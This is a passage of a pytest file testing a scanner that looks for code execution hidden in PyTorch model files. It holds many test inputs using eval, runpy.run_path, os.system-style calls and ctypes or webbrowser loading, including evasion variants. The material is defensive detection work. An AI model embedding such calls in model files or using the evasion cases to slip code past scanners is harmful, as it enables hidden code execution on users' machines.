            b"\x00\xffsink = eval\nsink = len\ndef benign():\n    return sink('1')\n",
            (b"\x00\xffmodule = __builtins__\nmodule = object()\ndef benign():\n    return module.eval('1')\n"),
            b"\x00\xffsink = eval\ndef benign():\n    sink('1')\n    sink = len\n",
            (b"\x00\xffclass Container:\n    sink = eval\n    def benign(self):\n        return sink('1')\n"),
            (b"\x00\xffclass Outer:\n    sink = eval\n    class Inner:\n        result = sink('1')\n"),
            (b"\x00\xffclass Benign:\n    sink = eval\n    values = [sink('1') for _ in [1]]\n"),
            (b"\x00\xffsink = eval\ndef benign():\n    global sink\n    sink = len\n    return sink('1')\n"),
            (
                b"\x00\xffdef outer():\n"
                b"    sink = eval\n"
                b"    def benign():\n"
                b"        nonlocal sink\n"
                b"        sink = len\n"
                b"        return sink('1')\n"
                b"    return benign()\n"
            ),
            (
                b"\x00\xffsink = eval\n"
                b"def benign():\n"
                b"    sink('1')\n"
                b"    def inner(value=(sink := len)):\n"
                b"        return value\n"
            ),
            (b"\x00\xffsink = eval\ndef benign(manager):\n    with manager() as sink:\n        return sink('1')\n"),
            b"\x00\xffdef benign():\n    sink = eval\n    del sink\n    return sink('1')\n",
            (
                b"\x00\xffdef benign():\n"
                b"    for sink in [eval, len]:\n"
                b"        for _ in [1]:\n"
                b"            break\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign(value):\n"
                b"    sink = eval\n"
                b"    match value:\n"
                b"        case 0:\n"
                b"            sink = len\n"
                b"        case _:\n"
                b"            sink = str\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign(flag):\n"
                b"    sink = eval\n"
                b"    if flag:\n"
                b"        return 0\n"
                b"    else:\n"
                b"        sink = len\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign(flag):\n"
                b"    sink = eval\n"
                b"    try:\n"
                b"        if flag:\n"
                b"            raise RuntimeError()\n"
                b"        sink = len\n"
                b"    except RuntimeError:\n"
                b"        return 0\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign(value):\n"
                b"    sink = len\n"
                b"    match value:\n"
                b"        case _ if False:\n"
                b"            sink = eval\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign(flag):\n"
                b"    sink = eval\n"
                b"    while flag:\n"
                b"        sink = eval\n"
                b"        flag = False\n"
                b"    else:\n"
                b"        sink = len\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign(flag):\n"
                b"    sink = eval\n"
                b"    while flag:\n"
                b"        sink = len\n"
                b"    else:\n"
                b"        sink = str\n"
                b"    return sink('1')\n"
            ),
            (
                b"\x00\xffdef benign(condition):\n"
                b"    sink = eval\n"
                b"    if condition:\n"
                b"        sink = len\n"
                b"    else:\n"
                b"        sink = str\n"
                b"    return sink('1')\n"
            ),
        ],
    )
    def test_scan_model_does_not_retain_shadowed_builtin_aliases(self, data: bytes) -> None:
        _assert_no_critical_builtin_findings(data)

    @pytest.mark.parametrize(
        "data",
        [
            b"\x00\xffdef benign(stream):\n    return stream.open('x')\n",
            b"\x00\xffdef benign():\n    return 'open'\n",
        ],
    )
    def test_scan_model_does_not_flag_method_or_literal_as_builtin_call(self, data: bytes) -> None:
        detector = JITScriptDetector()

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert not any(finding.type == "dangerous_builtin" for finding in findings)
        assert not any(finding.type == "ast_dangerous_call" for finding in findings)
        assert not any(finding.severity == "CRITICAL" for finding in findings)

    @pytest.mark.parametrize(
        "data",
        [
            b"\x00\xffdef benign():\n    return 'eval(1)'\n",
            b"\x00\xffdef benign():\n    # eval(1)\n    return 1\n",
        ],
    )
    def test_scan_model_does_not_flag_literal_or_comment_execution_pattern(self, data: bytes) -> None:
        detector = JITScriptDetector()

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert not any(
            finding.type == "code_execution_pattern" and finding.pattern == "eval() call detected"
            for finding in findings
        )
        assert not any(finding.severity == "CRITICAL" for finding in findings)

    def test_scan_model_carries_prefix_alias_shadowing_into_tail_context(self, window_padding: bytes) -> None:
        prefix = b"\x00\xffclass Safe:\n    run_path = len\nimport runpy as rp\nrp = Safe()\n" + b"# prefix\n" * 1024
        tail = b"def payload():\n    return rp.run_path([])\n"
        source = prefix + window_padding + tail

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_detects_middle_tail_alias_with_prefix_context(self, window_padding: bytes) -> None:
        tail_prefix = b"".join(f"def benign_tail_{index}():\n    return {index}\n\x00".encode() for index in range(24))
        tail_suffix = b"".join(f"def after_tail_{index}():\n    return {index}\n\x00".encode() for index in range(24))
        source = (
            b"\x00\xffimport runpy as rp\n"
            + window_padding * 2
            + b"\x00\xff"
            + tail_prefix
            + b"def payload():\n    return rp.run_path('payload.py')\n\x00"
            + tail_suffix
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_preserves_full_prefixed_tail_context(self) -> None:
        size = jit_script_module._EMBEDDED_PYTHON_SCAN_WINDOW_BYTES
        call = b"\n    return runner.run_path('payload.py')\n"
        # The call ends at the window boundary. Restoring the import pushes it past the limit.
        tail = b"\n\x00\xffdef payload():\n    #".ljust(size - len(call)) + call
        source = b"\x00\xffimport runpy as runner\n" + b"#".ljust(size * 2) + tail

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "expression",
        [
            b"rp.run_path('payload.py')",
            b"((rp).run_path)('payload.py')",
            b"(\n        rp.run_path\n    )('payload.py')",
        ],
    )
    def test_scan_model_detects_framed_tail_alias_with_prefix_context(
        self, window_padding: bytes, expression: bytes
    ) -> None:
        tail = b"\x00\xffdef payload():\n    return " + expression + b"\n"
        source = b"\x00\xffimport runpy as rp\n" + window_padding * 2 + tail

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_tail_alias_after_noisy_prefix_context_budget(self, window_padding: bytes) -> None:
        # Fill the import context before the alias needed in the tail window.
        limit = jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES
        noise = b"import runpy as unused_".ljust(limit - 1, b"x") + b"\n"
        source = (
            b"\x00\xff"
            + noise
            + b"import runpy as rp\n"
            + window_padding * 2
            + b"def payload():\n    return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("assignment", "call"),
        [
            (b"callbacks = [eval]\n", b"callbacks[0]('1+1')"),
            (b"callbacks = {'run': eval}\n", b"callbacks['run']('1+1')"),
        ],
    )
    def test_scan_model_detects_tail_builtin_call_from_prefix_container_context(
        self,
        detector: JITScriptDetector,
        window_padding: bytes,
        assignment: bytes,
        call: bytes,
    ) -> None:
        source = b"\x00\xff" + assignment + window_padding * 2 + b"def payload():\n    return " + call + b"\n"

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)

    def test_scan_model_ignores_overwritten_prefix_container_context(
        self, detector: JITScriptDetector, window_padding: bytes
    ) -> None:
        source = (
            b"\x00\xffcallbacks = [eval]\n"
            b"callbacks[0] = len\n" + window_padding * 2 + b"def benign():\n    return callbacks[0]('1+1')\n"
        )

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert not any(finding.type == "dangerous_builtin" for finding in findings)

    def test_scan_model_detects_prefix_alias_call_after_middle_tail_start(self, window_padding: bytes) -> None:
        harmless_tail = b"".join(
            f"def harmless_{index}():\n    return {index}\n}}\x00".encode()
            for index in range(2 * jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS + 4)
        )
        source = (
            b"\x00\xffimport runpy as rp\n"
            + window_padding * 2
            + harmless_tail
            + b"def payload():\n    return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_does_not_hoist_function_local_prefix_import_into_tail_context(
        self, window_padding: bytes
    ) -> None:
        source = (
            b"\x00\xffdef helper():\n"
            b"    import runpy as rp\n" + window_padding * 2 + b"def payload():\n"
            b"    import os\n"
            b"    return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_does_not_use_commented_prefix_import_as_tail_context(self, window_padding: bytes) -> None:
        source = (
            b"\x00\xff# import runpy as rp\n"
            + window_padding * 2
            + b"def payload():\n    return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_does_not_parse_docstring_priority_import_as_statement(self) -> None:
        detector = JITScriptDetector()
        source = b'\x00\xffdef payload():\n    """\n    import os\n    """\n    return 1\n\x00MODEL-FRAMING'

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert not any(f.type in {"dangerous_import", "code_execution_pattern"} for f in findings)

    def test_scan_model_ignores_late_priority_alias_use_inside_multiline_string_with_trigger(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy as rp\n"
            + padding
            + b'import os\ntext = """\nrp.run_path("payload.py")\n"""\n'
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_does_not_hoist_prefix_import_from_triple_quoted_string(self, window_padding: bytes) -> None:
        source = (
            b'\x00\xfftext = """\nimport runpy as rp\n"""\n'
            + window_padding * 2
            + b"def payload():\n    return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_does_not_hoist_prefix_import_after_escaped_triple_quote(self, window_padding: bytes) -> None:
        source = (
            b'\x00\xfftext = """\nnot close \\"""\nimport runpy as rp\n"""\n'
            + window_padding * 2
            + b"def payload():\n    return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_detects_restored_runpy_execution_after_static_overwrite(self) -> None:
        source = (
            b"def payload():\n"
            b"    original = runpy.run_path\n"
            b"    runpy.run_path = len\n"
            b"    runpy.run_path = original\n"
            b"    return runpy.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_priority_snippets_require_import_boundaries_after_cap(self) -> None:
        leading_candidates = [
            _snippet_candidate((f"import harmless_{index}\n".encode(), (index, index + 1)))
            for index in range(jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS)
        ]
        host_candidate = _snippet_candidate((b"import host_123\n", (100, 101)))
        system_candidate = _snippet_candidate((b"class System:\n    pass\n", (200, 201)))
        os_candidate = _snippet_candidate((b"import os\n", (300, 301)))
        aliased_runpy_candidate = _snippet_candidate((b"import harmless as h, runpy as rp\n", (350, 351)))
        continued_runpy_candidate = _snippet_candidate((b"import harmless as h, \\\n    runpy as rp\n", (375, 376)))
        continued_from_runpy_candidate = _snippet_candidate((b"from runpy\\\n import run_path\n", (400, 401)))
        runpy_candidate = _snippet_candidate((b"from runpy import run_path\n", (425, 426)))

        selected = jit_script_module._select_prioritized_embedded_python_snippets(
            [
                *leading_candidates,
                host_candidate,
                system_candidate,
                os_candidate,
                aliased_runpy_candidate,
                continued_runpy_candidate,
                continued_from_runpy_candidate,
                runpy_candidate,
            ],
            None,
        )[0]

        selected_candidates = {candidate for candidate, _span, _real_ranges in selected}
        assert host_candidate[0] not in selected_candidates
        assert system_candidate[0] not in selected_candidates
        assert os_candidate[0] in selected_candidates
        assert aliased_runpy_candidate[0] in selected_candidates
        assert continued_runpy_candidate[0] in selected_candidates
        assert continued_from_runpy_candidate[0] in selected_candidates
        assert runpy_candidate[0] in selected_candidates

    def test_leading_alias_cannot_displace_the_last_embedded_call(self, detector: JITScriptDetector) -> None:
        data = b"cb=len\n" + b"def g(): pass\n\x00" * 9 + b"q=[[eval]];q.__getitem__(0)[0]('0')"
        assert any(f.builtin == "eval" for f in detector.scan_model(data, "pytorch", "archive/code/model.py"))

    def test_prioritized_snippet_budget_counts_unique_spans(self) -> None:
        duplicate = (b"import harmless\n", (0, 16), ((0, 16),))
        unique = (b"import later\n", (20, 32), ((20, 32),))

        selected, omitted_spans = jit_script_module._select_prioritized_embedded_python_snippets(
            [*[duplicate] * jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS, unique]
        )

        assert selected == [duplicate, unique]
        assert omitted_spans == []

    def test_priority_snippets_are_budgeted_and_bounded_after_default_cap(self) -> None:
        leading_candidates = [
            _snippet_candidate((f"import harmless_{index}\n".encode(), (index, index + 1)))
            for index in range(jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS)
        ]
        priority_payload = b"import os\n" + (b"# pad\n" * 4000)
        priority_candidates = [
            _snippet_candidate(
                (
                    priority_payload,
                    (
                        1_000 + index * len(priority_payload),
                        1_000 + (index + 1) * len(priority_payload),
                    ),
                )
            )
            for index in range(jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPETS + 4)
        ]

        selected = jit_script_module._select_prioritized_embedded_python_snippets(
            [*leading_candidates, *priority_candidates], None
        )[0]

        assert len(selected) == (
            jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS
            + jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPETS
        )
        priority_selected = selected[jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS :]
        assert all(
            len(candidate) <= jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES
            for candidate, _span, _real_ranges in priority_selected
        )

    def test_candidate_extraction_bounds_dense_assignments_and_keeps_late_priority_import(self) -> None:
        assignments = b"".join(f"value_{index} = {index}\n".encode() for index in range(1_000))
        priority_source = b"import runpy as rp\nrp.run_path('payload.py')\n"
        source = assignments + priority_source

        candidates = jit_script_module._candidate_embedded_python_snippets(source)

        assert len(candidates) <= jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 2
        assert any(bytes(candidate).startswith(b"import runpy as rp\n") for candidate, _span, _ranges in candidates)

    def test_scan_model_ignores_binary_framed_top_level_replaced_runpy_execution(self) -> None:
        source = b"\x00\xffimport runpy\nrunpy.run_path = len\nrunpy.run_path([])\n\x00MODEL-FRAMING"

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_detects_binary_framed_long_tail_alias_aware_runpy_execution(self) -> None:
        tail = b"\n".join(b"tail" for _ in range(jit_script_module._MAX_SNIPPET_PARSE_TRIM_ATTEMPTS + 20))
        source = (
            b"\x00\xffdef payload():\n    from runpy import run_path as run\n    return run('payload.py')\n\x00" + tail
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_binary_prefixed_replaced_runpy_execution(self, detector: JITScriptDetector) -> None:
        source = b"\x00\xffdef payload():\n    import runpy\n    runpy.run_path = len\n    return runpy.run_path([])\n"

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert findings == []

    def test_scan_model_ignores_lossy_decoded_string_literal_runpy_execution(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    # ignored invalid bytes: "
            + (b"\xff" * 64)
            + b"\n    return \"runpy.run_path('payload.py')\"\n\x00\xffMODEL-FRAMING"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_ignores_framed_runpy_call_inside_multiline_literal(self) -> None:
        source = b"\x00\xffimport runpy as rp\npayload = '''\n\x00\xff((rp).run_path)('safe')\n'''\n"

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_preserves_raw_runpy_match_after_benign_parsed_snippet(self) -> None:
        source = (
            b"def benign():\n"
            b"    return \"runpy.run_path('payload.py')\"\n"
            b"}\n"
            b"def payload():\n"
            b"if True print('broken')\n"
            b"runpy.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_binary_framed_webbrowser_and_ctypes_calls(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import builtins\n"
            b"    import ctypes\n"
            b"    import os\n"
            b"    import webbrowser\n"
            b"    webbrowser.get().open.__call__('https://example.invalid')\n"
            b"    webbrowser.get().__getattribute__('open')('https://example.invalid')\n"
            b"    ctypes.windll.kernel32\n"
            b"    ctypes.cdll['msvcrt'].printf(b'x')\n"
            b"    ctypes.cdll.__getitem__('msvcrt')\n"
            b"    loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    loader_kw = ctypes.LibraryLoader(dlltype=ctypes.CDLL)\n"
            b"    loader_alias = ctypes.LibraryLoader(ctypes.cdll._dlltype)\n"
            b"    loader_method = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    loader.msvcrt.printf(b'x')\n"
            b"    loader_kw.payload.printf(b'x')\n"
            b"    loader_alias.aliaslib.printf(b'x')\n"
            b"    loader_method.LoadLibrary('methodlib')\n"
            b"    loader_method.__getitem__('getitemlib')\n"
            b"    loader_method.LoadLibrary(name='keywordlib')\n"
            b"    loader_method.__getitem__(name='keywordgetitem')\n"
            b"    loader_variable = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    library_name = 'variablelib'\n"
            b"    loader_variable.LoadLibrary(library_name)\n"
            b"    loader_variable.__getitem__(library_name)\n"
            b"    ctypes.LibraryLoader.LoadLibrary(ctypes.cdll, 'unboundlib')\n"
            b"    ctypes.LibraryLoader.__getitem__(ctypes.cdll, 'unboundgetitem')\n"
            b"    ctypes.LibraryLoader.LoadLibrary(self=ctypes.cdll, name='selfkeywordlib')\n"
            b"    ctypes.LibraryLoader.__getitem__(self=ctypes.cdll, name='selfkeywordgetitem')\n"
            b"    object.__getattribute__(ctypes.cdll, 'LoadLibrary')('objectmethodlib')\n"
            b"    object.__getattribute__(ctypes.cdll, '__getitem__')('objectgetitem')\n"
            b"    ctypes.windll.kernel32 = len\n"
            b"    ctypes.windll.__getattr__('kernel32')\n"
            b"    loader_conditional = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    conditional_load = loader_conditional.LoadLibrary\n"
            b"    if flag:\n"
            b"        conditional_load = ctypes.LibraryLoader\n"
            b"    conditional_load('conditionalmethod')\n"
            b"    ctypes.cdll.augmented += 1\n"
            b"    loader_augmented = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    loader_augmented.augmented += 1\n"
            b"    class MyCDLL(ctypes.CDLL):\n"
            b"        pass\n"
            b"    ctypes.LibraryLoader(MyCDLL).subclasslib\n"
            b"    getattr(ctypes.windll, 'user32')\n"
            b"    ctypes.windll.__getattr__('advapi32')\n"
            b"    ctypes.cdll.__getattr__(name='keywordgetattr')\n"
            b"    ctypes.LibraryLoader(*(ctypes.CDLL,)).unpacklib\n"
            b"    class SafeBase:\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            self.name = name\n"
            b"    class ExplicitSuperCDLL(SafeBase, ctypes.CDLL):\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            super(SafeBase, self).__init__(name)\n"
            b"    ctypes.LibraryLoader(ExplicitSuperCDLL).superlib\n"
            b"    return getattr(ctypes.LibraryLoader(ctypes.CDLL), 'attrlib')\n"
            b"\x00MODEL-FRAMING"
        )

        patterns = _execution_patterns(source)
        assert "Web browser launch detected" in patterns
        assert "Native library loading detected" in patterns

    def test_scan_model_preserves_dynamic_member_risk_after_conditional_overwrite(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import ctypes\n"
            b"    import webbrowser\n"
            b"    browser = webbrowser.get()\n"
            b"    if replace:\n"
            b"        browser.open = len\n"
            b"        ctypes.windll.kernel32 = len\n"
            b"    browser.open('https://example.invalid')\n"
            b"    return ctypes.windll.kernel32\n"
            b"\x00MODEL-FRAMING"
        )

        patterns = _execution_patterns(source)
        assert "Web browser launch detected" in patterns
        assert "Native library loading detected" in patterns

    def test_scan_model_keeps_webbrowser_member_overwrites_controller_local(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import webbrowser\n"
            b"    safe_browser = webbrowser.get('safe')\n"
            b"    safe_browser.open = len\n"
            b"    other_browser = webbrowser.get('other')\n"
            b"    return other_browser.open('https://example.invalid')\n"
            b"\x00MODEL-FRAMING"
        )

        assert "Web browser launch detected" in _execution_patterns(source)

    def test_scan_model_keeps_library_loader_member_overwrites_instance_local(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import ctypes\n"
            b"    safe_loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    safe_loader.payload = len\n"
            b"    other_loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    return other_loader.payload\n"
            b"\x00MODEL-FRAMING"
        )

        assert "Native library loading detected" in _execution_patterns(source)

    def test_scan_model_detects_hasattr_ctypes_load_and_local_init_alias(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import ctypes\n"
            b"    hasattr(ctypes.cdll, 'hasattrlib')\n"
            b"    hasattr(ctypes.LibraryLoader(ctypes.CDLL), 'hasattrpayload')\n"
            b"    ctypes.cdll.__getattr__(name='keywordgetattr')\n"
            b"    ctypes.LibraryLoader(*(ctypes.CDLL,)).starredlib\n"
            b"    class LocalAliasCDLL(ctypes.CDLL):\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            init = ctypes.CDLL.__init__\n"
            b"            init(self, name)\n"
            b"    ctypes.LibraryLoader(LocalAliasCDLL).localaliaslib\n"
            b"    class Safe:\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            self.name = name\n"
            b"    class SkipSafeCDLL(Safe, ctypes.CDLL):\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            super(Safe, self).__init__(name)\n"
            b"    ctypes.LibraryLoader(SkipSafeCDLL).superskiplib\n"
            b"    class ClassBodyInitCDLL(Safe, ctypes.CDLL):\n"
            b"        __init__ = ctypes.CDLL.__init__\n"
            b"    ctypes.LibraryLoader(ClassBodyInitCDLL).classbodyinitlib\n"
            b"\x00MODEL-FRAMING"
        )

        assert "Native library loading detected" in _execution_patterns(source)

    def test_scan_model_preserves_dynamic_member_risk_after_reassignment_and_delete(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import ctypes\n"
            b"    import webbrowser\n"
            b"    browser = webbrowser.get('safe')\n"
            b"    browser.open = len\n"
            b"    browser = webbrowser.get('other')\n"
            b"    browser.open('https://example.invalid')\n"
            b"    other = webbrowser.get()\n"
            b"    other.open = len\n"
            b"    del other.open\n"
            b"    other.open('https://example.invalid')\n"
            b"    loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    loader.payload = len\n"
            b"    loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    loader.payload\n"
            b"    other_loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    other_loader.payload = len\n"
            b"    del other_loader.payload\n"
            b"    other_loader.payload\n"
            b"    ctypes.windll.payload = len\n"
            b"    del ctypes.windll.payload\n"
            b"    return ctypes.windll.payload\n"
            b"\x00MODEL-FRAMING"
        )

        patterns = _execution_patterns(source)
        assert "Web browser launch detected" in patterns
        assert "Native library loading detected" in patterns

    def test_scan_model_detects_ctypes_cdll_subclass_class_local_initializer_alias(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import ctypes\n"
            b"    class MyCDLL(ctypes.CDLL):\n"
            b"        init = ctypes.CDLL.__init__\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            self.init(name)\n"
            b"    return ctypes.LibraryLoader(MyCDLL).payload\n"
            b"\x00MODEL-FRAMING"
        )

        assert "Native library loading detected" in _execution_patterns(source)

    def test_scan_model_ignores_unreachable_ctypes_cdll_subclass_initializer(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import ctypes\n"
            b"    class SafeCDLL(ctypes.CDLL):\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            if False:\n"
            b"                super().__init__(name)\n"
            b"    return ctypes.LibraryLoader(SafeCDLL).payload\n"
            b"\x00MODEL-FRAMING"
        )

        assert "Native library loading detected" not in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("payload", "expected_pattern"),
        [
            (
                b"def payload():\n    import webbrowser as wb\n    return wb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"def payload():\n    import ctypes as ct\n    return ct.CDLL('libpayload.so')\n",
                "Native library loading detected",
            ),
        ],
    )
    def test_scan_model_detects_late_priority_webbrowser_and_ctypes_aliases(
        self, payload: bytes, expected_pattern: str
    ) -> None:
        leading_blocks = b"".join(
            f"def benign_{index}():\n    return {index}\n\x00".encode()
            for index in range(jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS + 2)
        )
        source = b"\x00\xff" + leading_blocks + payload

        assert expected_pattern in _execution_patterns(source)

    def test_scan_model_ignores_safe_webbrowser_get_overwrite(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import webbrowser\n"
            b"    webbrowser.get = len\n"
            b"    return webbrowser.get([]).open('https://example.invalid')\n"
            b"\x00MODEL-FRAMING"
        )

        assert "Web browser launch detected" not in _execution_patterns(source)

    def test_scan_model_ignores_non_loading_ctypes_subclass_initializers(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import ctypes\n"
            b"    class Safe:\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            self.name = name\n"
            b"    class NoLoad(Safe, ctypes.CDLL):\n"
            b"        pass\n"
            b"    ctypes.LibraryLoader(NoLoad).payload\n"
            b"    NoLoad('/missing')\n"
            b"    class MissingNameSuperCDLL(ctypes.CDLL):\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            super().__init__()\n"
            b"    ctypes.LibraryLoader(MissingNameSuperCDLL).payload\n"
            b"    MissingNameSuperCDLL('/missing')\n"
            b"    class DeadDelegateCDLL(ctypes.CDLL):\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            if False:\n"
            b"                ctypes.CDLL.__init__(self, name)\n"
            b"    ctypes.LibraryLoader(DeadDelegateCDLL).payload\n"
            b"    DeadDelegateCDLL('/missing')\n"
            b"    class InstanceShadowCDLL(ctypes.CDLL):\n"
            b"        init = ctypes.CDLL.__init__\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            self.init = lambda name: None\n"
            b"            self.init(name)\n"
            b"    ctypes.LibraryLoader(InstanceShadowCDLL).payload\n"
            b"    InstanceShadowCDLL('/missing')\n"
            b"    class NewSkipsInitCDLL(ctypes.CDLL):\n"
            b"        def __new__(cls, name: str):\n"
            b"            return object()\n"
            b"    ctypes.LibraryLoader(NewSkipsInitCDLL).payload\n"
            b"    NewSkipsInitCDLL('/missing')\n"
            b"\x00MODEL-FRAMING"
        )

        assert "Native library loading detected" not in _execution_patterns(source)

    def test_scan_model_ignores_safe_webbrowser_method_overwrite_and_invalid_libraryloader(self) -> None:
        detector = JITScriptDetector()
        source = (
            b"\x00\xffdef payload():\n"
            b"    import ctypes\n"
            b"    import webbrowser\n"
            b"    browser = webbrowser.get()\n"
            b"    browser.open = len\n"
            b"    browser.open([])\n"
            b"    loader = ctypes.LibraryLoader(len)\n"
            b"    loader.payload.printf(b'x')\n"
            b"    load = ctypes.cdll.LoadLibrary\n"
            b"    class_attr = ctypes.LibraryLoader.payload\n"
            b"    ctypes.windll.kernel32 = len\n"
            b"    getattr(ctypes.windll, 'kernel32')\n"
            b"    getattr(object=ctypes.cdll, name='msvcrt')\n"
            b"    ctypes.windll.kernel32\n"
            b"    ctypes.cdll.__getattribute__('msvcrt')\n"
            b"    object.__getattribute__(ctypes.cdll, 'msvcrt')\n"
            b"    os.__getattr__('system')('id')\n"
            b"    builtins.__getattr__('eval')('1')\n"
            b"    other = browser\n"
            b"    browser.open = len\n"
            b"    browser = webbrowser.get()\n"
            b"    other.open([])\n"
            b"    other_loader = loader\n"
            b"    loader.payload = len\n"
            b"    loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            b"    other_loader.payload([])\n"
            b"    ctypes.LibraryLoader = len\n"
            b"    ctypes.LibraryLoader(ctypes.CDLL).payload\n"
            b"    class SafeCDLL(ctypes.CDLL):\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            pass\n"
            b"    ctypes.LibraryLoader(SafeCDLL).payload\n"
            b"    SafeCDLL('/missing')\n"
            b"    class Safe:\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            self.name = name\n"
            b"    class NoLoad(Safe, ctypes.CDLL):\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            super().__init__(name)\n"
            b"    ctypes.LibraryLoader(NoLoad).payload\n"
            b"    NoLoad('/missing')\n"
            b"    class OverwrittenInitCDLL(ctypes.CDLL):\n"
            b"        init = ctypes.CDLL.__init__\n"
            b"        def init(self, name: str) -> None:\n"
            b"            pass\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            self.init(name)\n"
            b"    ctypes.LibraryLoader(OverwrittenInitCDLL).payload\n"
            b"    OverwrittenInitCDLL('/missing')\n"
            b"    class SafeNestedCDLL(ctypes.CDLL):\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            def later() -> None:\n"
            b"                ctypes.CDLL.__init__(self, name)\n"
            b"    ctypes.LibraryLoader(SafeNestedCDLL).payload\n"
            b"    SafeNestedCDLL('/missing')\n"
            b"    class SafeShadowCDLL(ctypes.CDLL):\n"
            b"        init = ctypes.CDLL.__init__\n"
            b"        def __init__(self, name: str) -> None:\n"
            b"            self.init = lambda name: None\n"
            b"            self.init(name)\n"
            b"    ctypes.LibraryLoader(SafeShadowCDLL).payload\n"
            b"    SafeShadowCDLL('/missing')\n"
            b"    class SafeNewCDLL(ctypes.CDLL):\n"
            b"        def __new__(cls, name: str):\n"
            b"            return object()\n"
            b"    ctypes.LibraryLoader(SafeNewCDLL).payload\n"
            b"    SafeNewCDLL('/missing')\n"
